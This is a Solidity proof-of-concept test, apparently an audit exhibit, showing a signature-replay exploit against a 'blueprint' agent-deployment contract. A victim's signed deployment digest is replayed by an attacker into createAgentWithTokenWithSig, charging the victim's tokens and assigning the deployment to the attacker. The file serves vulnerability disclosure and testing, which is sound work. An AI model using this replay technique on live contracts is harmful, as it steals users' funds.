// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L10_r2 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xB0B);
    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin sets up payment
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has tokens and approves (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment request digest (intended for a relayer)
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker replays the signature into createAgentWithTokenWithSig,
        // charging the victim and assigning the deployment to the attacker.
        vm.prank(ATTACKER);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, ATTACKER, SERVER_URL, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        assertLt(victimAfter, victimBefore, "victim not charged");

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, ATTACKER, "attacker not worker");
    }
}
